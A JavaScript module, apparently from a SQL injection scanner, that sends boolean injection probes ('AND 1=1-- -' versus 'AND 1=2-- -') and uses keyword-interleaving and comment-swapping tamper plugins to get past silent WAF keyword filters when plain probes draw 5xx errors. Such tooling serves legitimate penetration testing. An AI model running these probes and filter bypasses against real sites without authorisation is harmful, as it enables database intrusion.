import { buildInjectionRequest } from '../../engine/injection.js';
import { stripEchoedPayload } from '../../engine/echoStrip.js';
import { BOUNDARY_CANDIDATES } from '../../engine/detectorSupport/boundary.js';
import { applyTampers } from '../tamper/applyTampers.js';
import { chunkSimilarity } from '../statsHelper.js';

const FILTER_BYPASS_PLUGINS = ['keywordinterleave', 'dash2hash'];
const MAX_FILTER_PROBE_POINTS = 3;
const SIMILARITY_LIMIT = 0.85;

/** @param {any} response @param {string} payload @returns {string} */
function normalizedBody(response, payload) {
  return String(stripEchoedPayload(response?.data, payload) ?? '')
    .replace(/\s+/g, ' ')
    .trim();
}

/** @param {any} httpClient @param {any} target @param {any} point @param {string} value @param {any} config @param {number} timeoutMs @returns {Promise<any|null>} */
async function sendProbeRequest(httpClient, target, point, value, config, timeoutMs) {
  const request = buildInjectionRequest(target, point, value);
  try {
    return await httpClient.request({ ...request, timeoutMs, retry: 0, cookieJar: config.cookieJar !== false });
  } catch {
    return null;
  }
}

/** @param {any} response @returns {boolean} */
function usableProbeResponse(response) {
  return !!response && response.status >= 200 && response.status < 300;
}

/** @param {any} trueA @param {any} falseA @param {any} trueB @param {any} falseB @param {string} truePayload @param {string} falsePayload @returns {{valid:boolean,similarity:number}} */
function stableAndDistinct(trueA, falseA, trueB, falseB, truePayload, falsePayload) {
  const trueBodyA = normalizedBody(trueA, truePayload);
  const falseBodyA = normalizedBody(falseA, falsePayload);
  const trueBodyB = normalizedBody(trueB, truePayload);
  const falseBodyB = normalizedBody(falseB, falsePayload);
  const trueStable = chunkSimilarity(trueBodyA, trueBodyB) >= SIMILARITY_LIMIT;
  const falseStable = chunkSimilarity(falseBodyA, falseBodyB) >= SIMILARITY_LIMIT;
  const firstDifferent = chunkSimilarity(trueBodyA, falseBodyA) < SIMILARITY_LIMIT;
  const secondDifferent = chunkSimilarity(trueBodyB, falseBodyB) < SIMILARITY_LIMIT;
  return {
    valid: trueStable && falseStable && firstDifferent && secondDifferent,
    similarity: Math.max(chunkSimilarity(trueBodyA, falseBodyA), chunkSimilarity(trueBodyB, falseBodyB)),
  };
}

/** @param {any} response @returns {boolean} */
function isServerError(response) {
  return !!response && response.status >= 500 && response.status <= 599;
}

/** @param {{orig:string,boundary:string,tamperCtx:any,send:(value:string)=>Promise<any>}} options @returns {Promise<{similarity:number}|null>} */
async function probeDoubleWrite({ orig, boundary, tamperCtx, send }) {
  const truePayload = applyTampers(`${orig}${boundary} AND 1=1-- -`, tamperCtx, FILTER_BYPASS_PLUGINS);
  const falsePayload = applyTampers(`${orig}${boundary} AND 1=2-- -`, tamperCtx, FILTER_BYPASS_PLUGINS);
  const [trueA, falseA] = await Promise.all([send(truePayload), send(falsePayload)]);
  if (![trueA, falseA].every(usableProbeResponse)) return null;
  if (chunkSimilarity(normalizedBody(trueA, truePayload), normalizedBody(falseA, falsePayload)) >= SIMILARITY_LIMIT) return null;
  const [trueB, falseB] = await Promise.all([send(truePayload), send(falsePayload)]);
  if (![trueB, falseB].every(usableProbeResponse)) return null;
  const comparison = stableAndDistinct(trueA, falseA, trueB, falseB, truePayload, falsePayload);
  return comparison.valid ? comparison : null;
}

/** @param {any} point @param {any} cfg @returns {{boundaries:string[],knownDbms:string|null,tamperCtxs:any[]}} */
function probeContexts(point, cfg) {
  const knownDbms = point.dbms || cfg.dbms || null;
  return {
    boundaries: point.boundary ? [point.boundary] : [...new Set(['', ...BOUNDARY_CANDIDATES])],
    knownDbms,
    tamperCtxs: knownDbms
      ? [{ config: cfg, dbms: knownDbms }]
      : [{ config: cfg }, { config: cfg, dbms: 'MySQL' }],
  };
}

/**
 * 静默关键词过滤探针：原始 AND/-- 探针触发 5xx，但双写链的真假探针均 2xx 且稳定显著不同。
 * 只有同时满足这些条件才返回证据，避免仅凭 5xx 对所有点盲重跑。
 * @returns {Promise<object|null>}
 */
export async function probeSilentKeywordFilter({ httpClient, target, point, config = {}, timeoutMs = 6000 }) {
  if (!httpClient || !target || !point) return null;
  const cfg = /** @type {any} */ (config || {});
  const orig = point.originalValue || '1';
  // 静默过滤会把普通闭合探测的真假响应一起变成固定 5xx，须用绕过链复核候选。
  const { boundaries, knownDbms, tamperCtxs } = probeContexts(point, cfg);
  const send = (value) => sendProbeRequest(httpClient, target, point, value, cfg, timeoutMs);
  for (const boundary of boundaries) {
    const rawValue = `${orig}${boundary} AND 1=1-- -`;
    const raw = await send(rawValue);
    if (!isServerError(raw)) continue;
    for (const tamperCtx of tamperCtxs) {
      const comparison = await probeDoubleWrite({ orig, boundary, tamperCtx, send });
      if (!comparison) continue;
      point.boundary = boundary;
      return {
        point,
        boundary,
        dbmsHint: !knownDbms && tamperCtx.dbms === 'MySQL' ? 'MySQL' : null,
        plugins: [...FILTER_BYPASS_PLUGINS],
        rawStatus: raw.status,
        similarity: comparison.similarity,
        evidence: 'raw keyword probe 5xx; double-write true/false probes stable and distinct',
      };
    }
  }
  return null;
}

/** @param {{candidates?:any[],points?:any[],foundByPoint?:Map<string,any>,httpClient:any,target:any,config?:object,timeoutMs?:number}} options @returns {Promise<object|null>} */
async function findSilentFilterProbe({ candidates, points, foundByPoint, httpClient, target, config, timeoutMs }) {
  // [A/B 2026-12-27] 允许直接指定候选（严格证据模式要先验 error-only 点），否则按未命中点取前 3 个。
  const list = candidates ?? (points || []).filter((point) => !foundByPoint?.has(point.id));
  for (const point of list.slice(0, MAX_FILTER_PROBE_POINTS)) {
    const probe = await probeSilentKeywordFilter({ httpClient, target, point, config, timeoutMs });
    if (probe) return probe;
  }
  return null;
}

/** @param {Map<string,any>} foundByPoint @returns {any[]} */
function errorOnlyCandidates(foundByPoint) {
  return [...foundByPoint.values()]
    .filter((entry) => entry.found.some((hit) => hit.technique === 'error'))
    .filter((entry) => !entry.found.some((hit) => hit.technique === 'union' || hit.technique === 'boolean'))
    .map((entry) => entry.point);
}

/** @param {{enabled:boolean,fiveXx:number,points:any[],foundByPoint:Map<string,any>,httpClient:any,target:any,config?:object,timeoutMs?:number,strictEvidence?:boolean}} options @returns {Promise<object>} */
export async function planFilterAdaptive({
  enabled,
  fiveXx,
  points,
  foundByPoint,
  httpClient,
  target,
  config = {},
  timeoutMs = 6000,
  // [A/B 2026-12-27] 严格证据模式：error-only 不再单独构成触发条件，必须由静默过滤探针
  // （原始探针 5xx + 双写真假稳定显著不同）实证。用于对比「error-only 即触发」的请求成本与误触发。
  strictEvidence = false,
}) {
  if (!enabled || fiveXx <= 0) {
    return { triggered: false, retryPoints: [], probePoint: null, evidence: null, errorOnlyPoints: [] };
  }
  const errorOnlyPoints = errorOnlyCandidates(foundByPoint);
  if (errorOnlyPoints.length && !strictEvidence) {
    return {
      triggered: true,
      retryPoints: errorOnlyPoints,
      probePoint: errorOnlyPoints[0] || null,
      evidence: { mode: 'errorOnly' },
      errorOnlyPoints,
    };
  }
  const rest = points.filter((point) => !foundByPoint.has(point.id) && !errorOnlyPoints.includes(point));
  const probe = await findSilentFilterProbe({ candidates: [...errorOnlyPoints, ...rest], httpClient, target, config, timeoutMs });
  if (!probe) {
    return { triggered: false, retryPoints: [], probePoint: null, evidence: null, errorOnlyPoints };
  }
  const viaErrorOnly = errorOnlyPoints.includes(probe.point);
  return {
    triggered: true,
    retryPoints: viaErrorOnly ? errorOnlyPoints : [probe.point],
    probePoint: probe.point,
    evidence: viaErrorOnly ? { ...probe, mode: 'errorOnly+probe' } : probe,
    errorOnlyPoints,
  };
}

export default planFilterAdaptive;
